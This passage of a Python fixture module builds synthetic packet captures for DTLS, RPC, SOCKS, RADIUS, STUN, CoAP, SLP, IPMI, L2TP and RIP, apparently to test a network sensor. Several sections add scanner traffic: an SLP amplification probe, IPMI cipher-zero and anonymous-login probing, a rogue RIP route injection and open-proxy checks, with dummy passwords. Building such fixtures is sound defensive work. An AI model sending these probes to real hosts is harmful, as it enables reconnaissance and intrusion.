    '48ce3d03010703420004f96f4b948da619acb865e5ee2880723128ebdd0e92ae2481d5ba52d0f46f7bc0af3c7c5e46973e3b'
    '0e4741806201562644cfe6e37ac4ddda5d77092ce87aac63a3793077301d0603551d0e041604147bbe8a66bb3c46c5d27bfc'
    'eae8dc43d7edb8cf9f301f0603551d230418301680147bbe8a66bb3c46c5d27bfceae8dc43d7edb8cf9f300f0603551d1301'
    '01ff040530030101ff30240603551d11041d301b820c64746c732e6578616d706c65820b76706e2e6578616d706c65300a06'
    '082a8648ce3d0403020348003045022079292eecf5aff6a3fca1b6e016f0802a72600585c00abf4af5c940fbea6d63300221'
    '00e53ec5406887ca9133d90f82166b0d8570a9b59fc564f78d6062815aae1aacac')
_DTLS_COOKIE = bytes(range(16))


def _dtls_record(content_type, payload, epoch=0, seq=0):
    return struct.pack('!BHH', content_type, 0xfefd, epoch) + seq.to_bytes(6, 'big') + struct.pack('!H', len(payload)) + payload


def _dtls_handshake(kind, body, message_seq):
    length = len(body).to_bytes(3, 'big')
    return bytes([kind]) + length + struct.pack('!H', message_seq) + b'\x00\x00\x00' + length + body


def _tls_extension(kind, data):
    return struct.pack('!HH', kind, len(data)) + data


def _client_hello(cookie=b''):
    name = b'dtls.example'
    sni = _tls_extension(0, struct.pack('!HBH', len(name) + 3, 0, len(name)) + name)
    alpn = _tls_extension(16, struct.pack('!H', 7) + b'\x06webrtc')
    srtp = _tls_extension(14, struct.pack('!HHH', 4, 0x0001, 0x0007) + b'\x00')
    groups = _tls_extension(10, struct.pack('!HH', 2, 0x0017)) + _tls_extension(11, b'\x01\x00')
    extensions = sni + alpn + srtp + groups
    return (struct.pack('!H', 0xfefd) + b'\x11' * 32 + b'\x00' + bytes([len(cookie)]) + cookie
            + struct.pack('!HHBB', 2, 0xc02b, 1, 0) + struct.pack('!H', len(extensions)) + extensions)


def dtls_packets():
    srtp = _tls_extension(14, struct.pack('!HH', 2, 0x0001) + b'\x00')
    alpn = _tls_extension(16, struct.pack('!H', 7) + b'\x06webrtc')
    server_hello = (struct.pack('!H', 0xfefd) + b'\x22' * 32 + b'\x00' + struct.pack('!HB', 0xc02b, 0)
                    + struct.pack('!H', len(srtp + alpn)) + srtp + alpn)
    certificate = (len(DTLS_CERTIFICATE) + 3).to_bytes(3, 'big') + len(DTLS_CERTIFICATE).to_bytes(3, 'big') + DTLS_CERTIFICATE
    flight = (_dtls_record(22, _dtls_handshake(2, server_hello, 1), seq=1)
              + _dtls_record(22, _dtls_handshake(11, certificate, 2), seq=2)
              + _dtls_record(22, _dtls_handshake(14, b'', 3), seq=3))
    finished = b'\x33' * 40

    def client(payload):
        return _udp_packet(DTLS_CLIENT, DTLS_SERVER, 50000, 4433, payload)

    def server(payload):
        return _udp_packet(DTLS_SERVER, DTLS_CLIENT, 4433, 50000, payload)
    return [client(_dtls_record(22, _dtls_handshake(1, _client_hello(), 0))),
            server(_dtls_record(22, _dtls_handshake(3, struct.pack('!HB', 0xfefd, 16) + _DTLS_COOKIE, 0))),
            client(_dtls_record(22, _dtls_handshake(1, _client_hello(_DTLS_COOKIE), 1), seq=1)),
            server(flight),
            client(_dtls_record(20, b'\x01', seq=2) + _dtls_record(22, finished, epoch=1)),
            server(_dtls_record(20, b'\x01', seq=4) + _dtls_record(22, finished, epoch=1)),
            _udp_packet(DTLS_SCANNER, DTLS_SERVER, 41000, 4433, _dtls_record(22, _dtls_handshake(1, _client_hello(), 0)))]


def write_dtls_pcap(path):
    write_pcap(path, dtls_packets())


# ---------------------------------------------------------------- ONC RPC
#
# A client (RPC_CLIENT) and an NFS server (RPC_SERVER), over UDP: the
# portmapper's DUMP (three programs registered) and GETPORT for mountd,
# mountd's MNT of /export/home as AUTH_UNIX client1 (uid 1000) and its
# EXPORT list, a GETPORT for a program not registered - and a scanner's
# DUMP nobody answered.

RPC_CLIENT, RPC_SERVER, RPC_SCANNER = '10.1.0.30', '10.1.0.40', '198.51.100.7'


def _xdr(*values):
    return b''.join(struct.pack('!I', v) for v in values)


def _xdr_string(text):
    raw = text.encode()
    return _xdr(len(raw)) + raw + b'\x00' * (-len(raw) % 4)


def _rpc_call(xid, program, version, procedure, args=b'', cred=_xdr(0, 0)):
    return _xdr(xid, 0, 2, program, version, procedure) + cred + _xdr(0, 0) + args


def _rpc_reply(xid, results=b''):
    return _xdr(xid, 1, 0, 0, 0, 0) + results          # accepted, AUTH_NULL verifier, SUCCESS


def rpc_packets():
    unix = _xdr(0) + _xdr_string('client1') + _xdr(1000, 1000, 1, 1000)
    cred = _xdr(1, len(unix)) + unix
    mappings = _xdr(1, 100000, 2, 17, 111, 1, 100005, 3, 17, 20048, 1, 100003, 3, 6, 2049, 0)
    exports = _xdr(1) + _xdr_string('/export/home') + _xdr(1) + _xdr_string('10.1.0.0/24') + _xdr(0, 0)

    def exchange(port, server_port, call, reply):
        return [_udp_packet(RPC_CLIENT, RPC_SERVER, port, server_port, call),
                _udp_packet(RPC_SERVER, RPC_CLIENT, server_port, port, reply)]
    return (exchange(700, 111, _rpc_call(1, 100000, 2, 4), _rpc_reply(1, mappings))
            + exchange(701, 111, _rpc_call(2, 100000, 2, 3, _xdr(100005, 3, 17, 0)), _rpc_reply(2, _xdr(20048)))
            + exchange(702, 20048, _rpc_call(3, 100005, 3, 1, _xdr_string('/export/home'), cred),
                       _rpc_reply(3, _xdr(0) + _xdr_string('ABCDEFGH') + _xdr(1, 1)))
            + exchange(703, 20048, _rpc_call(4, 100005, 3, 5), _rpc_reply(4, exports))
            + exchange(704, 111, _rpc_call(6, 100000, 2, 3, _xdr(100099, 1, 17, 0)), _rpc_reply(6, _xdr(0)))
            + [_udp_packet(RPC_SCANNER, RPC_SERVER, 40000, 111, _rpc_call(5, 100000, 2, 4))])


def write_rpc_pcap(path):
    write_pcap(path, rpc_packets())


# ---------------------------------------------------------------- SOCKS
#
# Clients through a SOCKS proxy (SOCKS_PROXY, port 1080): a SOCKS5
# CONNECT by name with no login, then an HTTP request through the tunnel;
# a SOCKS5 login and a CONNECT the proxy's ruleset refuses; a SOCKS4a
# CONNECT by name and a SOCKS4 one by address, refused; and an open-proxy
# check that offers no method the proxy accepts.

SOCKS_CLIENT, SOCKS_PROXY, SOCKS_SCANNER = '10.1.0.31', '10.1.0.45', '198.51.100.9'


def socks_packets():
    def session(client, cport, exchanges):
        tcp = _Tcp(client, SOCKS_PROXY, cport, 1080)
        pkts = tcp.open()
        for request, reply in exchanges:
            pkts += tcp.send(True, request)
            if reply:
                pkts += tcp.send(False, reply)
        return pkts + tcp.close()

    name = b'files.example.net'
    return (session(SOCKS_CLIENT, 42001, [
                (b'\x05\x01\x00', b'\x05\x00'),
                (b'\x05\x01\x00\x03' + bytes([len(name)]) + name + struct.pack('!H', 80),
                 b'\x05\x00\x00\x01' + socket.inet_aton('192.0.2.10') + struct.pack('!H', 50123)),
                (b'GET /update.bin HTTP/1.1\r\nHost: files.example.net\r\n\r\n',
                 b'HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok')])
            + session(SOCKS_CLIENT, 42002, [
                (b'\x05\x02\x00\x02', b'\x05\x02'),
                (b'\x01\x09proxyuser\x06hunter', b'\x01\x00'),
                (b'\x05\x01\x00\x01' + socket.inet_aton('203.0.113.25') + struct.pack('!H', 25),
                 b'\x05\x02\x00\x01' + b'\x00' * 6)])
            + session(SOCKS_CLIENT, 42003, [
                (b'\x04\x01' + struct.pack('!H', 80) + b'\x00\x00\x00\x01' + b'bob\x00' + b'example.org\x00',
                 b'\x00\x5a' + struct.pack('!H', 80) + socket.inet_aton('198.51.100.80'))])
            + session(SOCKS_CLIENT, 42004, [
                (b'\x04\x01' + struct.pack('!H', 6667) + socket.inet_aton('192.0.2.67') + b'\x00',
                 b'\x00\x5b' + b'\x00' * 6)])
            + session(SOCKS_SCANNER, 51000, [(b'\x05\x01\x02', b'\x05\xff')]))


def write_socks_pcap(path):
    write_pcap(path, socks_packets())


# ---------------------------------------------------------------- RADIUS
#
# A Wi-Fi controller (RADIUS_NAS) asking its RADIUS server: alice's PEAP
# login, challenged then accepted; bob's PAP login, rejected with a reply
# message; carol's request sent twice before it was accepted; alice's
# accounting Start and Stop - and a scanner's Access-Request nobody
# answered.

RADIUS_NAS, RADIUS_SERVER, RADIUS_SCANNER = '10.1.0.2', '10.1.0.12', '198.51.100.11'


def _radius_attr(kind, value):
    if isinstance(value, int):
        value = struct.pack('!I', value)
    elif isinstance(value, str):
        value = value.encode()
    return struct.pack('!BB', kind, len(value) + 2) + value


def _radius(code, ident, attrs=()):
    body = b''.join(_radius_attr(k, v) for k, v in attrs)
    return struct.pack('!BBH', code, ident, 20 + len(body)) + bytes(range(16)) + body


def _eap(code, ident, kind=None, data=b''):
    body = (bytes([kind]) + data) if kind is not None else b''
    return struct.pack('!BBH', code, ident, 4 + len(body)) + body


def radius_packets():
    wifi = ((4, socket.inet_aton(RADIUS_NAS)), (32, 'wlc-1'), (30, '00-11-22-33-44-55:CorpWiFi'), (61, 19), (6, 2))

    def exchange(sport, dport, request, reply=None, client=RADIUS_NAS):
        pkts = [_udp_packet(client, RADIUS_SERVER, sport, dport, request)]
        if reply:
            pkts.append(_udp_packet(RADIUS_SERVER, client, dport, sport, reply))
        return pkts
    peap = 25
    return (exchange(50001, 1812, _radius(1, 1, ((1, 'alice'), (31, 'AA-BB-CC-DD-EE-01')) + wifi
                                          + ((79, _eap(2, 1, 1, b'alice')),)),
                     _radius(11, 1, ((79, _eap(1, 2, peap, b'\x20')), (24, 'state1'))))
            + exchange(50001, 1812, _radius(1, 2, ((1, 'alice'), (31, 'AA-BB-CC-DD-EE-01')) + wifi
                                            + ((79, _eap(2, 2, peap, b'\x00')), (24, 'state1'))),
                       _radius(2, 2, ((79, _eap(3, 2)), (18, 'Welcome, alice'), (8, socket.inet_aton('10.1.5.20')))))
            + exchange(50002, 1812, _radius(1, 3, ((1, 'bob'), (2, bytes(16)), (31, 'AA-BB-CC-DD-EE-02')) + wifi),
                       _radius(3, 3, ((18, 'Authentication failed'),)))
            + exchange(50003, 1812, _radius(1, 4, ((1, 'carol'), (2, bytes(16)), (31, 'AA-BB-CC-DD-EE-03')) + wifi))
            + exchange(50003, 1812, _radius(1, 4, ((1, 'carol'), (2, bytes(16)), (31, 'AA-BB-CC-DD-EE-03')) + wifi),
                       _radius(2, 4))
            + exchange(50004, 1813, _radius(4, 5, ((40, 1), (1, 'alice'), (44, 'sess-0001'),
                                                   (8, socket.inet_aton('10.1.5.20')), (31, 'AA-BB-CC-DD-EE-01')) + wifi),
                       _radius(5, 5))
            + exchange(50004, 1813, _radius(4, 6, ((40, 2), (1, 'alice'), (44, 'sess-0001'), (46, 3600),
                                                   (42, 1048576), (43, 52428800), (49, 1),
                                                   (31, 'AA-BB-CC-DD-EE-01')) + wifi),
                       _radius(5, 6))
            + exchange(40001, 1812, _radius(1, 181, ((1, 'infragrab-0123@invalid.invalid'),)), client=RADIUS_SCANNER))


def write_radius_pcap(path):
    write_pcap(path, radius_packets())


# ---------------------------------------------------------------- STUN
#
# A client (STUN_CLIENT) asking a STUN server (STUN_SERVER, port 3478) its
# public address twice; a TURN Allocate refused for want of a login, then
# made with one (a relayed address, and the mapped one); a Binding over
# IPv6; and a scanner's Binding Request nobody answered.

STUN_CLIENT, STUN_SERVER, STUN_SCANNER = '10.1.0.34', '192.0.2.30', '198.51.100.12'
STUN_CLIENT6, STUN_SERVER6 = '2001:db8::34', '2001:db8::30'
_STUN_COOKIE = 0x2112A442


def _stun_attr(kind, value):
    return struct.pack('!HH', kind, len(value)) + value + b'\x00' * (-len(value) % 4)


def _stun_xor_address(address, port, txid):
    if ':' in address:
        raw = socket.inet_pton(socket.AF_INET6, address)
        key = struct.pack('!I', _STUN_COOKIE) + txid
        return struct.pack('!BBH', 0, 2, port ^ 0x2112) + bytes(a ^ b for a, b in zip(raw, key))
    raw = struct.unpack('!I', socket.inet_aton(address))[0]
    return struct.pack('!BBHI', 0, 1, port ^ 0x2112, raw ^ _STUN_COOKIE)


def _stun(kind, txid, attrs=()):
    body = b''.join(_stun_attr(k, v) for k, v in attrs)
    return struct.pack('!HHI', kind, len(body), _STUN_COOKIE) + txid + body


def _stun_error(code, reason):
    return struct.pack('!HBB', 0, code // 100, code % 100) + reason.encode()


def stun_packets():
    software, server_software = (0x8022, b'fixture-client 1.0'), (0x8022, b'fixture-stun 2.1')

    def exchange(client, server, sport, request, reply=None, udp=_udp_packet):
        pkts = [udp(client, server, sport, 3478, request)]
        if reply:
            pkts.append(udp(server, client, 3478, sport, reply))
        return pkts
    pkts = []
    for n in (1, 2):
        txid = bytes([n]) * 12
        pkts += exchange(STUN_CLIENT, STUN_SERVER, 40001, _stun(0x0001, txid, (software,)),
                         _stun(0x0101, txid, ((0x0020, _stun_xor_address('203.0.113.50', 40001, txid)),
                                              server_software)))
    refused, allowed = b'\x03' * 12, b'\x04' * 12
    transport = (0x0019, bytes([17, 0, 0, 0]))
    pkts += exchange(STUN_CLIENT, STUN_SERVER, 40002, _stun(0x0003, refused, (transport, software)),
                     _stun(0x0113, refused, ((0x0009, _stun_error(401, 'Unauthorized')), (0x0014, b'example.org'),
                                             (0x0015, b'nonce-1'), server_software)))
    pkts += exchange(STUN_CLIENT, STUN_SERVER, 40002,
                     _stun(0x0003, allowed, (transport, (0x0006, b'turnuser'), (0x0014, b'example.org'),
                                             (0x0015, b'nonce-1'), (0x0008, bytes(20)), software)),
                     _stun(0x0103, allowed, ((0x0016, _stun_xor_address('192.0.2.30', 50000, allowed)),
                                             (0x0020, _stun_xor_address('203.0.113.50', 40002, allowed)),
                                             (0x000d, struct.pack('!I', 600)), (0x0008, bytes(20)), server_software)))
    six = b'\x05' * 12
    pkts += exchange(STUN_CLIENT6, STUN_SERVER6, 40003, _stun(0x0001, six),
                     _stun(0x0101, six, ((0x0020, _stun_xor_address('2001:db8:ffff::50', 40003, six)),)),
                     udp=_udp6_packet)
    pkts += exchange(STUN_SCANNER, STUN_SERVER, 41000, _stun(0x0001, b'\x06' * 12))
    return pkts


def write_stun_pcap(path):
    write_pcap(path, stun_packets())


# ---------------------------------------------------------------- CoAP
#
# A client (COAP_CLIENT) and a sensor (COAP_DEVICE, port 5683): discovery
# of its resources (/.well-known/core); a temperature read, sent twice
# before its answer; a PUT the device refused; a non-confirmable GET
# answered by a separate non-confirmable 4.04; a CoAP ping - and a
# scanner's discovery nobody answered.

COAP_CLIENT, COAP_DEVICE, COAP_SCANNER = '10.1.0.36', '10.1.0.56', '198.51.100.13'
COAP_RESOURCES = b'</sensors/temp>;rt="temperature";if="sensor",</sensors/light>;rt="light-lux",</config>'


def _coap(kind, code, mid, token=b'', options=(), payload=b''):
    out, last = bytearray([0x40 | kind << 4 | len(token), code]) + struct.pack('!H', mid) + token, 0
    for number, value in sorted(options, key=lambda o: o[0]):
        if isinstance(value, int):
            value = value.to_bytes((value.bit_length() + 7) // 8, 'big')
        elif isinstance(value, str):
            value = value.encode()
        delta, length = number - last, len(value)
        out += bytes([min(delta, 13) << 4 | min(length, 13)])
        out += bytes([delta - 13]) if delta >= 13 else b''
        out += bytes([length - 13]) if length >= 13 else b''
        out += value
        last = number
    return bytes(out) + (b'\xff' + payload if payload else b'')


def coap_packets():
    con, non, ack, rst = 0, 1, 2, 3
    get, put = 1, 3

    def request(client, sport, message):
        return _udp_packet(client, COAP_DEVICE, sport, 5683, message)

    def answer(sport, message):
        return _udp_packet(COAP_DEVICE, COAP_CLIENT, 5683, sport, message)
    path = lambda *parts: tuple((11, p) for p in parts)
    temp = _coap(con, get, 2, b'\x02', path('sensors', 'temp') + ((15, 'unit=c'),))
    return [request(COAP_CLIENT, 45001, _coap(con, get, 1, b'\x01', path('.well-known', 'core') + ((17, 40),))),
            answer(45001, _coap(ack, 69, 1, b'\x01', ((12, 40),), COAP_RESOURCES)),
            request(COAP_CLIENT, 45001, temp), request(COAP_CLIENT, 45001, temp),
            answer(45001, _coap(ack, 69, 2, b'\x02', ((12, 50),), b'{"t":21.5}')),
            request(COAP_CLIENT, 45001, _coap(con, put, 3, b'\x03', path('config') + ((12, 60),), b'\xa1\x01\x02')),
            answer(45001, _coap(ack, 129, 3, b'\x03')),
            request(COAP_CLIENT, 45001, _coap(non, get, 4, b'\x04', path('missing'))),
            answer(45001, _coap(non, 132, 900, b'\x04')),
            request(COAP_CLIENT, 45001, _coap(con, 0, 5)),
            answer(45001, _coap(rst, 0, 5)),
            request(COAP_SCANNER, 46000, _coap(con, get, 7, b'\x07', path('.well-known', 'core')))]


def write_coap_pcap(path):
    write_pcap(path, coap_packets())


# ---------------------------------------------------------------- SLP

# A client (SLP_CLIENT) asking an ESXi host (SLP_HOST, port 427) for its
# service types, then for its vSphere service and that service's
# attributes, and for a scope it doesn't serve; the client asking on the
# SLP multicast group, answered by the host directly; a scanner
# (SLP_SCANNER) registering a service with the host, and asking for its
# service types without an answer - the amplification probe; and the
# host announcing itself as a directory agent.
SLP_CLIENT, SLP_HOST, SLP_SCANNER, SLP_MULTICAST = '10.1.0.37', '10.1.0.57', '198.51.100.14', '239.255.255.253'
SLP_URL = 'service:VMwareInfrastructure://esx01.example.org'
SLP_ATTRIBUTES = '(product="VMware ESXi 7.0.3 build-19193900"),(hostname=esx01)'


def _slp_string(value):
    raw = value.encode()
    return struct.pack('!H', len(raw)) + raw


def _slp_url(url, lifetime=10800):
    return b'\0' + struct.pack('!H', lifetime) + _slp_string(url) + b'\0'


def _slp(function, xid, body, flags=0):
    """An SLPv2 message (RFC 2608): the header, language 'en', then body."""
    lang = _slp_string('en')
    length = 14 + len(lang) - 2 + len(body)
    return (bytes([2, function]) + length.to_bytes(3, 'big') + struct.pack('!H', flags) + b'\0\0\0' +
            struct.pack('!H', xid) + lang + body)


def slp_packets():
    def ask(src, sport, dst, message):
        return _udp_packet(src, dst, sport, 427, message)

    def answer(dport, message):
        return _udp_packet(SLP_HOST, SLP_CLIENT, 427, dport, message)
    s = _slp_string
    service_request = lambda xid, kind, scope, flags=0: _slp(1, xid, s('') + s(kind) + s(scope) + s('') + s(''), flags)
    type_request = lambda xid: _slp(9, xid, s('') + b'\xff\xff' + s('DEFAULT'))
    return [ask(SLP_CLIENT, 50001, SLP_HOST, type_request(1)),
            answer(50001, _slp(10, 1, b'\0\0' + s('service:VMwareInfrastructure,service:wbem'))),
            ask(SLP_CLIENT, 50001, SLP_HOST, service_request(2, 'service:VMwareInfrastructure', 'DEFAULT')),
            answer(50001, _slp(2, 2, b'\0\0\0\1' + _slp_url(SLP_URL))),
            ask(SLP_CLIENT, 50001, SLP_HOST, _slp(6, 3, s('') + s(SLP_URL) + s('DEFAULT') + s('') + s(''))),
            answer(50001, _slp(7, 3, b'\0\0' + s(SLP_ATTRIBUTES) + b'\0')),
            ask(SLP_CLIENT, 50001, SLP_HOST, service_request(4, 'service:wbem', 'LAB')),
            answer(50001, _slp(2, 4, b'\0\4\0\0')),
            ask(SLP_CLIENT, 50002, SLP_MULTICAST, service_request(5, 'service:directory-agent', 'DEFAULT', 0x2000)),
            answer(50002, _slp(8, 5, b'\0\0' + struct.pack('!I', 1700000000) + s('service:directory-agent://10.1.0.57') +
                               s('DEFAULT') + s('') + s('') + b'\0')),
            ask(SLP_SCANNER, 51000, SLP_HOST, _slp(3, 6, _slp_url('service:printer:lpr://198.51.100.14', 65535) +
                                                   s('service:printer:lpr') + s('DEFAULT') + s('(x=' + 'A' * 40 + ')') +
                                                   b'\0', flags=0x4000)),
            _udp_packet(SLP_HOST, SLP_SCANNER, 427, 51000, _slp(5, 6, b'\0\0')),
            ask(SLP_SCANNER, 51001, SLP_HOST, type_request(7)),
            _udp_packet(SLP_HOST, '255.255.255.255', 427, 427,
                        _slp(11, 0, s('service:service-agent://10.1.0.57') + s('DEFAULT') + s('') + b'\0'))]


def write_slp_pcap(path):
    write_pcap(path, slp_packets())


# ---------------------------------------------------------------- IPMI

# An admin console (IPMI_CONSOLE) pinging a server's BMC (IPMI_BMC, port
# 623), asking its authentication capabilities and opening an IPMI 2.0
# session - its RAKP messages, one with the BMC's password hash, follow
# and must never be read; a scanner (IPMI_SCANNER) asking an older BMC
# (IPMI_OLD_BMC) that lets in anonymous logins and accepts cipher zero,
# and pinging an address with no BMC.
IPMI_CONSOLE, IPMI_BMC, IPMI_OLD_BMC, IPMI_SCANNER = '10.1.0.38', '10.1.0.58', '10.1.0.59', '198.51.100.15'
IPMI_NOBODY = '10.1.0.60'
IPMI_RAKP2_HMAC = bytes(range(0x40, 0x54))


def _ipmb(netfn, command, data, request):
    """An IPMB message: requests from the console's software ID (0x81) to
    the BMC (0x20), responses back, with their checksums."""
    target, source = (0x20, 0x81) if request else (0x81, 0x20)
    head = bytes([target, netfn << 2])
    body = bytes([source, 0, command]) + data
    check = lambda b: (-sum(b)) & 0xff
    return head + bytes([check(head)]) + body + bytes([check(body)])


def _ipmi15(message):
    return b'\x06\x00\xff\x07' + b'\x00' + b'\0' * 8 + bytes([len(message)]) + message


def _ipmi20(kind, payload):
    return b'\x06\x00\xff\x07' + bytes([0x06, kind]) + b'\0' * 8 + struct.pack('<H', len(payload)) + payload


def _ipmi_algorithms(auth, integrity, confidentiality):
    return b''.join(bytes([i, 0, 0, 8, alg, 0, 0, 0]) for i, alg in enumerate((auth, integrity, confidentiality)))


def ipmi_packets():
    ping = b'\x06\x00\xff\x06' + b'\x00\x00\x11\xbe\x80\x01\x00\x00'
    pong = b'\x06\x00\xff\x06' + b'\x00\x00\x11\xbe\x40\x01\x00\x10' + b'\x00\x00\x11\xbe' + b'\0' * 4 + b'\x81\x00' + b'\0' * 6
    caps_request = _ipmi15(_ipmb(0x06, 0x38, b'\x8e\x04', True))
    modern = _ipmi15(_ipmb(0x07, 0x38, b'\x00\x01\x84\x04\x03\x00\x00\x00\x00', False))
    old = _ipmi15(_ipmb(0x07, 0x38, b'\x00\x01\x15\x07\x00\x00\x00\x00\x00', False))
    open_request = lambda algs: _ipmi20(0x10, b'\x01\x04\x00\x00' + b'\xa0\xa1\xa2\xa3' + _ipmi_algorithms(*algs))
    open_response = lambda algs: _ipmi20(0x11, b'\x01\x00\x04\x00' + b'\xa0\xa1\xa2\xa3' + b'\x10\x20\x30\x40' +
                                         _ipmi_algorithms(*algs))
    rakp1 = _ipmi20(0x12, b'\x02\x00\x00\x00\x10\x20\x30\x40' + b'\x55' * 16 + b'\x14\x00\x00' + bytes([5]) + b'admin')
    rakp2 = _ipmi20(0x13, b'\x02\x00\x00\x00\xa0\xa1\xa2\xa3' + b'\x66' * 16 + b'\x77' * 16 + IPMI_RAKP2_HMAC)

    def ask(src, sport, dst, message):
        return _udp_packet(src, dst, sport, 623, message)

    def answer(src, dst, dport, message):
        return _udp_packet(src, dst, 623, dport, message)
    return [ask(IPMI_CONSOLE, 50101, IPMI_BMC, ping), answer(IPMI_BMC, IPMI_CONSOLE, 50101, pong),
            ask(IPMI_CONSOLE, 50101, IPMI_BMC, caps_request), answer(IPMI_BMC, IPMI_CONSOLE, 50101, modern),
            ask(IPMI_CONSOLE, 50101, IPMI_BMC, open_request((1, 1, 1))),
            answer(IPMI_BMC, IPMI_CONSOLE, 50101, open_response((1, 1, 1))),
            ask(IPMI_CONSOLE, 50101, IPMI_BMC, rakp1), answer(IPMI_BMC, IPMI_CONSOLE, 50101, rakp2),
            ask(IPMI_SCANNER, 52000, IPMI_OLD_BMC, caps_request), answer(IPMI_OLD_BMC, IPMI_SCANNER, 52000, old),
            ask(IPMI_SCANNER, 52001, IPMI_OLD_BMC, open_request((0, 0, 0))),
            answer(IPMI_OLD_BMC, IPMI_SCANNER, 52001, open_response((0, 0, 0))),
            ask(IPMI_SCANNER, 52002, IPMI_NOBODY, ping)]


def write_ipmi_pcap(path):
    write_pcap(path, ipmi_packets())


# ---------------------------------------------------------------- L2TP

# A Windows client (L2TP_CLIENT) opening an authenticated control
# connection to a VPN server (L2TP_SERVER, port 1701), placing a call
# whose PPP crosses the tunnel, then clearing the call and the tunnel; a
# scanner (L2TP_SCANNER) nobody answered; and another the server refused.
# The tunnel's challenge and response, and the PPP, must never be kept.
L2TP_CLIENT, L2TP_SERVER, L2TP_SCANNER, L2TP_REFUSED = '10.1.0.39', '10.1.0.61', '198.51.100.16', '198.51.100.17'
L2TP_CHALLENGE = bytes(range(0x30, 0x40))
L2TP_RESPONSE = bytes(range(0x60, 0x70))


def _l2tp_avp(kind, value, hidden=False):
    if isinstance(value, str):
        value = value.encode()
    return struct.pack('!HHH', 0x8000 | (0x4000 if hidden else 0) | (6 + len(value)), 0, kind) + value


def _l2tp_control(tunnel, session, ns, nr, avps=()):
    body = b''.join(avps)
    return struct.pack('!HHHHHH', 0xc802, 12 + len(body), tunnel, session, ns, nr) + body


def l2tp_packets():
    u16, u32 = (lambda n: struct.pack('!H', n)), (lambda n: struct.pack('!I', n))
    message = lambda n: _l2tp_avp(0, u16(n))

    def sccrq(host, vendor=None, firmware=None, challenge=None):
        avps = [message(1), _l2tp_avp(2, b'\x01\x00'), _l2tp_avp(3, u32(3)), _l2tp_avp(4, u32(0)),
                _l2tp_avp(7, host), _l2tp_avp(9, u16(1)), _l2tp_avp(10, u16(8))]
        if firmware is not None:
            avps.append(_l2tp_avp(6, u16(firmware)))
        if vendor:
            avps.append(_l2tp_avp(8, vendor))
        if challenge:
            avps.append(_l2tp_avp(11, challenge))
        return _l2tp_control(0, 0, 0, 0, avps)

    def up(message_bytes, sport=1701):
        return _udp_packet(L2TP_CLIENT, L2TP_SERVER, sport, 1701, message_bytes)

    def down(message_bytes, dst=L2TP_CLIENT, dport=1701):
        return _udp_packet(L2TP_SERVER, dst, 1701, dport, message_bytes)
    ppp = lambda tunnel, session: struct.pack('!HHH', 0x0002, tunnel, session) + b'\xff\x03\xc0\x21\x01\x01\x00\x04'
    return [up(sccrq('WIN-CLIENT7', 'Microsoft', 0x0601, L2TP_CHALLENGE)),
            down(_l2tp_control(1, 0, 0, 1, [message(2), _l2tp_avp(2, b'\x01\x00'), _l2tp_avp(3, u32(3)),
                                            _l2tp_avp(7, 'vpn-gw'), _l2tp_avp(8, 'xl2tpd'), _l2tp_avp(6, u16(0x0680)),
                                            _l2tp_avp(9, u16(7)), _l2tp_avp(11, L2TP_CHALLENGE[::-1]),
                                            _l2tp_avp(13, L2TP_RESPONSE)])),
            up(_l2tp_control(7, 0, 1, 1, [message(3), _l2tp_avp(13, L2TP_RESPONSE[::-1])])),
            down(_l2tp_control(1, 0, 1, 2)),
            up(_l2tp_control(7, 0, 2, 1, [message(10), _l2tp_avp(14, u16(3)), _l2tp_avp(15, u32(1)),
                                          _l2tp_avp(18, u32(0)), _l2tp_avp(22, '10.1.0.39')])),
            down(_l2tp_control(1, 3, 1, 3, [message(11), _l2tp_avp(14, u16(9))])),
            up(_l2tp_control(7, 9, 3, 2, [message(12), _l2tp_avp(24, u32(100000000)), _l2tp_avp(19, u32(1))])),
            up(ppp(7, 9)), down(ppp(1, 3)),
            up(_l2tp_control(7, 9, 4, 2, [message(14), _l2tp_avp(1, u16(3)), _l2tp_avp(14, u16(3))])),
            up(_l2tp_control(7, 0, 5, 2, [message(4), _l2tp_avp(1, u16(1)), _l2tp_avp(9, u16(1))])),
            _udp_packet(L2TP_SCANNER, L2TP_SERVER, 40000, 1701, sccrq('masscan1')),
            _udp_packet(L2TP_REFUSED, L2TP_SERVER, 40001, 1701, sccrq('l2tpscan', 'driftnet', 0x0123)),
            down(_l2tp_control(0, 0, 0, 1, [message(4), _l2tp_avp(1, u16(2) + u16(6) + b'not allowed'),
                                            _l2tp_avp(9, u16(2))]), L2TP_REFUSED, 40001)]


def write_l2tp_pcap(path):
    write_pcap(path, l2tp_packets())


# ---------------------------------------------------------------- RIP

# A router (RIP_ROUTER) multicasting two RIPv2 updates, authenticated
# with a simple password, the second withdrawing a route; a host
# (RIP_ROGUE) announcing a default route - an injection; a scanner
# (RIP_SCANNER) asking the router for its whole table and answered; and
# a RIPng router's update. The password must never be kept.
RIP_ROUTER, RIP_ROGUE, RIP_SCANNER, RIP_GROUP = '10.1.0.1', '10.1.0.66', '198.51.100.18', '224.0.0.9'
RIPNG_ROUTER, RIPNG_GROUP = 'fe80::1', 'ff02::9'
RIP_PASSWORD = b'r0uterPw'


def _rip(command, version, entries, password=None):
    out = bytes([command, version, 0, 0])
    if password:
        out += struct.pack('!HH', 0xffff, 2) + password.ljust(16, b'\0')
    for family, address, mask, hop, metric, tag in entries:
        out += struct.pack('!HH', family, tag) + socket.inet_aton(address) + socket.inet_aton(mask)
        out += socket.inet_aton(hop) + struct.pack('!I', metric)
    return out


def rip_packets():
    route = lambda address, mask, metric, hop='0.0.0.0', tag=0: (2, address, mask, hop, metric, tag)
    update = lambda metric: _rip(2, 2, [route('10.2.0.0', '255.255.0.0', 1),
                                        route('10.3.0.0', '255.255.0.0', metric, '10.1.0.2'),
                                        route('0.0.0.0', '0.0.0.0', 1, tag=7)], RIP_PASSWORD)
    ripng = (bytes([2, 1, 0, 0]) + socket.inet_pton(socket.AF_INET6, '2001:db8:1::') + struct.pack('!HBB', 0, 48, 1) +
             socket.inet_pton(socket.AF_INET6, '2001:db8:2::') + struct.pack('!HBB', 0, 48, 3))
    return [_udp_packet(RIP_ROUTER, RIP_GROUP, 520, 520, update(2)),
            _udp_packet(RIP_ROGUE, RIP_GROUP, 520, 520, _rip(2, 2, [route('0.0.0.0', '0.0.0.0', 1)])),
            _udp_packet(RIP_ROUTER, RIP_GROUP, 520, 520, update(16)),
            _udp_packet(RIP_SCANNER, RIP_ROUTER, 40520, 520, _rip(1, 1, [(0, '0.0.0.0', '0.0.0.0', '0.0.0.0', 16, 0)])),
